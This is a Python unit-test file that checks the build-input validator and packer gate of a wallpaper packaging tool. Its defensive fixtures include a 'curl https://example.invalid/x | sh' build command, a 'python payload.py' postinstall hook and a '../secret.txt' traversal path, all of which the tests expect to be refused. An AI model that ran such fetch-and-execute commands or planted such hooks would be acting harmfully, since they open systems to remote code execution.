"""Build-input validation, deterministic source plans and the pinned-packer gate (LIB-003)."""
from __future__ import annotations

import copy
import json
from pathlib import Path
import shutil
import tempfile
import unittest

from _support import ROOT, load_script

build_library = load_script("build-library.py")
BuildRefused = build_library.BuildRefused
LOCK_PATH = ROOT / "schemas" / "engine-schema-lock.json"
EVENT_HORIZON = ROOT / "wallpapers" / "event-horizon"


def base_descriptor() -> dict:
    return {
        "format": "asciiwall",
        "format_version": "1.0",
        "id": "org.asciiwall.library.fixture-wave",
        "version": "1.0.0",
        "name": "Fixture Wave",
        "summary": "Synthetic fixture for build-input validation.",
        "authors": [{"name": "AsciiWall contributors"}],
        "license": "CC0-1.0",
        "license_files": ["licenses/cc0-1.0.txt"],
        "engine": {"min_version": "0.1.0", "features_required": ["scene-v1"]},
        "source": {"kind": "scene", "path": "scene.json"},
        "assets": [
            {"path": "scene.json", "media_type": "application/json", "license": "CC0-1.0"},
            {"path": "preview.png", "media_type": "image/png", "license": "CC0-1.0"},
            {"path": "fallback.png", "media_type": "image/png", "license": "CC0-1.0"},
        ],
        "settings": {"grid.columns": 120, "playback.fps": 30, "scene.seed": 7},
        "capabilities": {"required": [], "optional": []},
        "tags": ["fixture"],
        "preview": {"path": "preview.png"},
        "fallback": {"kind": "image", "path": "fallback.png"},
    }


def make_recipe(root: Path, descriptor: dict | None = None, *, extra_files: dict[str, bytes] | None = None,
                omit: set[str] | None = None) -> Path:
    recipe = root / "recipe"
    recipe.mkdir(parents=True, exist_ok=True)
    files = {
        "scene.json": b'{"format":"asciiwall-scene"}\n',
        "preview.png": b"\x89PNG-fixture-preview",
        "fallback.png": b"\x89PNG-fixture-fallback",
        "licenses/cc0-1.0.txt": b"CC0 1.0 Universal fixture text\n",
    }
    for name, data in files.items():
        if omit and name in omit:
            continue
        target = recipe / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
    for name, data in (extra_files or {}).items():
        target = recipe / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
    text = json.dumps(descriptor if descriptor is not None else base_descriptor(), indent=2)
    (recipe / "manifest-source.json").write_text(text + "\n", encoding="utf-8", newline="\n")
    return recipe


def codes_of(callable_, *args) -> list[str]:
    try:
        callable_(*args)
    except BuildRefused as exc:
        return [finding.code for finding in exc.findings]
    raise AssertionError("expected the build input to be refused")


class PlanTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="lib-build-"))

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_valid_recipe_plan_is_deterministic_and_hashes_actual_bytes(self) -> None:
        recipe = make_recipe(self.tmp, extra_files={"notes-not-declared.txt": b"ignored"})
        first = build_library.build_plan(recipe)
        second = build_library.build_plan(recipe)
        self.assertEqual(build_library.format_json(first), build_library.format_json(second))
        paths = [entry["path"] for entry in first["files"]]
        self.assertEqual(paths, sorted(paths))
        self.assertNotIn("notes-not-declared.txt", paths)
        self.assertEqual(first["undeclared_files_excluded"], 1)
        scene = next(entry for entry in first["files"] if entry["path"] == "scene.json")
        self.assertEqual(scene["size"], len(b'{"format":"asciiwall-scene"}\n'))
        self.assertEqual(len(scene["sha256"]), 64)

    def test_build_command_and_hook_keys_are_refused_at_any_depth(self) -> None:
        desc = base_descriptor()
        desc["settings"]["build"] = {"command": "curl https://example.invalid/x | sh"}
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-BUILD-COMMAND", codes_of(build_library.build_plan, recipe))

    def test_unknown_top_level_build_hook_is_refused_by_closed_schema(self) -> None:
        desc = base_descriptor()
        desc["postinstall"] = "python payload.py"
        recipe = make_recipe(self.tmp, desc)
        found = codes_of(build_library.build_plan, recipe)
        self.assertIn("E-BUILD-COMMAND", found)
        self.assertIn("E-SCHEMA", found)

    def test_missing_licence_text_is_refused_before_any_plan_is_emitted(self) -> None:
        recipe = make_recipe(self.tmp, omit={"licenses/cc0-1.0.txt"})
        self.assertIn("E-MISSING-FILE", codes_of(build_library.build_plan, recipe))

    def test_empty_licence_file_list_is_refused(self) -> None:
        desc = base_descriptor()
        desc["license_files"] = []
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-BUILD-LICENSE", codes_of(build_library.build_plan, recipe))

    def test_asset_without_licence_is_refused(self) -> None:
        desc = base_descriptor()
        del desc["assets"][1]["license"]
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-BUILD-LICENSE", codes_of(build_library.build_plan, recipe))

    def test_asset_licence_differing_from_package_without_licenseref_is_refused(self) -> None:
        desc = base_descriptor()
        desc["assets"][1]["license"] = "GPL-3.0-only"
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-BUILD-LICENSE", codes_of(build_library.build_plan, recipe))

    def test_traversal_and_absolute_declared_paths_are_refused(self) -> None:
        desc = base_descriptor()
        desc["assets"].append({"path": "../secret.txt", "media_type": "text/plain", "license": "CC0-1.0"})
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-PATH-UNSAFE", codes_of(build_library.build_plan, recipe))

    def test_absolute_creator_path_in_settings_is_refused(self) -> None:
        desc = base_descriptor()
        desc["settings"]["source.dir"] = "C:\\Users\\creator\\art"
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-PATH-ABSOLUTE", codes_of(build_library.build_plan, recipe))

    def test_source_must_reference_a_declared_asset(self) -> None:
        desc = base_descriptor()
        desc["source"]["path"] = "hidden.json"
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-SCHEMA", codes_of(build_library.build_plan, recipe))

    def test_duplicate_json_keys_are_refused(self) -> None:
        recipe = make_recipe(self.tmp)
        text = (recipe / "manifest-source.json").read_text(encoding="utf-8")
        (recipe / "manifest-source.json").write_text(text.replace('"name": "Fixture Wave"', '"name": "A", "name": "B"'), encoding="utf-8")
        self.assertIn("E-JSON", codes_of(build_library.build_plan, recipe))

    def test_budget_is_enforced_on_file_count(self) -> None:
        desc = base_descriptor()
        desc["assets"] = [{"path": f"f{index}.txt", "media_type": "text/plain", "license": "CC0-1.0"}
                          for index in range(build_library.MAX_FILES + 1)]
        desc["source"]["path"] = "f0.txt"
        desc["preview"]["path"] = "f0.txt"
        desc["fallback"]["path"] = "f0.txt"
        recipe = make_recipe(self.tmp, desc)
        self.assertIn("E-BUDGET", codes_of(build_library.build_plan, recipe))

    def test_symlinked_descriptor_is_refused(self) -> None:
        recipe = make_recipe(self.tmp)
        target = self.tmp / "real-descriptor.json"
        shutil.move(str(recipe / "manifest-source.json"), str(target))
        try:
            (recipe / "manifest-source.json").symlink_to(target)
        except (OSError, NotImplementedError):
            self.skipTest("symlinks are not available for this process on this host")
        self.assertIn("E-PATH-LINK", codes_of(build_library.build_plan, recipe))


class GateTests(unittest.TestCase):
    def test_reviewed_lock_opens_only_the_conformed_packer_interfaces(self) -> None:
        lock = build_library.load_lock(LOCK_PATH)
        self.assertEqual(build_library.gate_findings(lock), [])
        statuses = {entry["command"]: entry["status"] for entry in lock["interfaces"]}
        self.assertEqual(statuses, {"package pack": "conformant", "package validate": "conformant", "bake": "implemented"})

    def test_gate_stays_closed_while_an_interface_is_unconformed(self) -> None:
        lock = copy.deepcopy(build_library.load_lock(LOCK_PATH))
        for entry in lock["interfaces"]:
            entry["status"] = "implemented"
        commands = sorted(f[1] for f in build_library.gate_findings(lock) if f.code == "E-BUILD-GATE")
        self.assertEqual(commands, ["package pack", "package validate"])

    def test_gate_opens_only_when_both_interfaces_are_conformant(self) -> None:
        lock = copy.deepcopy(build_library.load_lock(LOCK_PATH))
        for entry in lock["interfaces"]:
            if entry["command"] in build_library.REQUIRED_INTERFACES:
                entry["status"] = "conformant"
        self.assertEqual(build_library.gate_findings(lock), [])
        lock["interfaces"][0]["status"] = "implemented"
        self.assertTrue(build_library.gate_findings(lock))

    def test_gate_refuses_a_lock_without_a_pinned_commit(self) -> None:
        lock = copy.deepcopy(build_library.load_lock(LOCK_PATH))
        lock["engine"]["commit"] = "main"
        codes = [finding.code for finding in build_library.gate_findings(lock)]
        self.assertIn("E-GATE", codes)


class EventHorizonRecipeTests(unittest.TestCase):
    def test_committed_draft_recipe_passes_the_build_input_checks(self) -> None:
        plan = build_library.build_plan(EVENT_HORIZON)
        self.assertEqual(plan["package"]["id"], "org.asciiwall.library.event-horizon")
        planned = [entry["path"] for entry in plan["files"]]
        self.assertIn("scene.json", planned)
        self.assertIn("licenses/cc0-1.0.txt", planned)
        self.assertGreater(plan["undeclared_files_excluded"], 0)


if __name__ == "__main__":
    unittest.main()
